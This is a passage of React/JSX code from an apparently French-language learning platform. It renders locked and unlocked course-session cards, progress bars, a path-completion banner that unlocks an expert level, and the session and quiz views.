                                <div style={{ width: 40, height: 40, borderRadius: 10, background: p.accentDim, border: `1px solid ${p.accentBorder}`, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 18, flexShrink: 0 }}>
                                  {!sUnlocked ? "🔒" : sDone ? Ic.check("#34d399", 16) : p.emoji}
                                </div>
                                <div>
                                  <div style={{ display: "flex", alignItems: "center", gap: 6, marginBottom: 3, flexWrap: "wrap" }}>
                                    <span className="badge badge-outline" style={{ color: p.accent, borderColor: p.accentBorder, fontSize: 9 }}>{p.tag}</span>
                                    {isCur && <span className="badge" style={{ background: "rgba(34,211,238,.08)", color: "var(--accent)", fontSize: 9 }}>Actif</span>}
                                    <span style={{ fontSize: 10.5, color: "var(--text3)" }}>{sess.cours.length} contenus</span>
                                  </div>
                                  <div className="level-bar" style={{ fontSize: 10 }}>Intermédiaire ⭐</div>
                                </div>
                              </div>
                              {sDone && <div style={{ width: 22, height: 22, borderRadius: "50%", background: "rgba(52,211,153,.1)", border: "1px solid rgba(52,211,153,.3)", display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0 }}>{Ic.check("#34d399", 10)}</div>}
                            </div>

                            <h3 style={{ fontSize: 13.5, fontWeight: 600, color: sUnlocked ? "var(--text)" : "var(--text3)", marginBottom: 4, lineHeight: 1.35 }}>{sess.title}</h3>
                            <p style={{ fontSize: 11.5, color: "var(--text3)", lineHeight: 1.55, marginBottom: 12 }}>{!sUnlocked ? "Complétez la session précédente pour débloquer." : sess.description}</p>

                            {sUnlocked && (
                              <>
                                <div style={{ display: "flex", gap: 5, marginBottom: 10, flexWrap: "wrap" }}>
                                  {sess.cours.filter(c => c.type === "video").length > 0 && <span style={{ padding: "1.5px 7px", borderRadius: 5, fontSize: 9.5, fontWeight: 600, background: "rgba(248,113,113,.08)", color: "#f87171" }}>▶ {sess.cours.filter(c => c.type === "video").length} vidéo</span>}
                                  {sess.cours.filter(c => c.type === "text").length > 0 && <span style={{ padding: "1.5px 7px", borderRadius: 5, fontSize: 9.5, fontWeight: 600, background: "rgba(167,139,250,.08)", color: "var(--accent2)" }}>▤ {sess.cours.filter(c => c.type === "text").length} lecture</span>}
                                  {quizzed > 0 && <span style={{ padding: "1.5px 7px", borderRadius: 5, fontSize: 9.5, fontWeight: 600, background: "rgba(52,211,153,.08)", color: "#34d399" }}>✓ {quizzed}/{sess.cours.length} quiz</span>}
                                </div>
                                <div className="prog prog-sm" style={{ marginBottom: 4 }}><div className="prog-fill" style={{ width: `${cpct}%`, background: `linear-gradient(90deg,${p.accent},${p.accent}88)` }} /></div>
                                <div style={{ fontSize: 10, color: "var(--text3)", marginBottom: 6 }}>{coursRead}/{sess.cours.length} contenus</div>
                              </>
                            )}

                            <div className="sep" style={{ marginBottom: 10 }} />
                            <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between" }}>
                              <div style={{ fontSize: 11, color: "var(--text3)", display: "flex", alignItems: "center", gap: 5 }}>
                                {Ic.book()} {sess.cours.length} contenus
                              </div>
                              {sDone
                                ? <div style={{ fontSize: 11.5, color: "#34d399", fontWeight: 600, display: "flex", alignItems: "center", gap: 5 }}>{Ic.check("#34d399")} Complétée</div>
                                : sUnlocked
                                ? <button className="btn btn-xs" style={{ background: p.accentDim, color: p.accent, border: `1px solid ${p.accentBorder}` }} onClick={e => { e.stopPropagation(); go("session", pIdx, sess.id); }}>
                                    {coursRead === 0 ? "Démarrer" : "Continuer"} {Ic.arrow(p.accent)}
                                  </button>
                                : <div style={{ fontSize: 11, color: "var(--text3)", display: "flex", alignItems: "center", gap: 4 }}>{Ic.lock()} Verrouillée</div>
                              }
                            </div>
                          </div>
                        </div>
                      );
                    })
                  )}
                </div>

                {/* Completion */}
                {completedSessions.size === TOTAL_SESSIONS && (
                  <div className="card as" style={{ padding: "28px 32px", marginTop: 18, borderColor: "rgba(52,211,153,.2)", background: "rgba(52,211,153,.03)" }}>
                    <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between", flexWrap: "wrap", gap: 16 }}>
                      <div>
                        <div style={{ display: "flex", alignItems: "center", gap: 10, marginBottom: 6 }}>
                          <div style={{ fontSize: 28 }}>⚡</div>
                          <div className="serif" style={{ fontSize: 24, color: "var(--text)", fontStyle: "italic" }}>Parcours Intermédiaire accompli</div>
                        </div>
                        <p style={{ fontSize: 13, color: "var(--text3)" }}>Tous les modules validés · {xp} XP accumulés</p>
                      </div>
                      <div style={{ display: "flex", gap: 10, flexWrap: "wrap" }}>
                        <div style={{ display: "inline-flex", alignItems: "center", gap: 8, padding: "9px 18px", borderRadius: 8, background: "rgba(52,211,153,.08)", border: "1px solid rgba(52,211,153,.2)", fontSize: 13, fontWeight: 600, color: "#34d399" }}>
                          {Ic.trophy("#34d399")} Niveau Expert débloqué
                        </div>
                        {onNavigateToPro && (
                          <button className="btn btn-primary btn-sm" onClick={onNavigateToPro}>
                            Passer au niveau Expert {Ic.arrow()}
                          </button>
                        )}
                      </div>
                    </div>
                  </div>
                )}
              </>
            )}

            {/* ─── SESSION ─── */}
            {view.s === "session" && currentP && currentS && (
              <SessionView
                parcours={currentP} session={currentS}
                completedCours={completedCours} coursQuizDone={coursQuizDone}
                onMarkCours={markCours} onMarkCoursQuiz={markCoursQuiz}
                onSessionQuiz={() => go("sessquiz", view.pIdx, view.sessionId)}
                onBack={() => go("dash")}
                onCoursConsulted={onCoursConsulted}
                onMiniQuizPersist={onSessionComplete}
              />
            )}

            {/* ─── SESSION QUIZ ─── */}
            {view.s === "sessquiz" && currentP && currentS && (
              <>
                <div style={{ display: "flex", alignItems: "center", gap: 10, marginBottom: 22 }}>
                  <button className="btn btn-subtle btn-xs" onClick={() => go("session", view.pIdx, view.sessionId)}>{Ic.back()} Retour au cours</button>
                  <span style={{ fontSize: 12, color: "var(--text3)" }}>
                    {currentS.cours.reduce((a, c) => a + c.quiz.length, 0)} questions · 90s · Seuil 60%
                  </span>
                </div>
                <SessionQuizView session={currentS} parcours={currentP} onComplete={completeSessionQuiz} onBack={() => go("session", view.pIdx, view.sessionId)} />
              </>
            )}
          </main>
        </div>
      </div>
    </>
  );
}
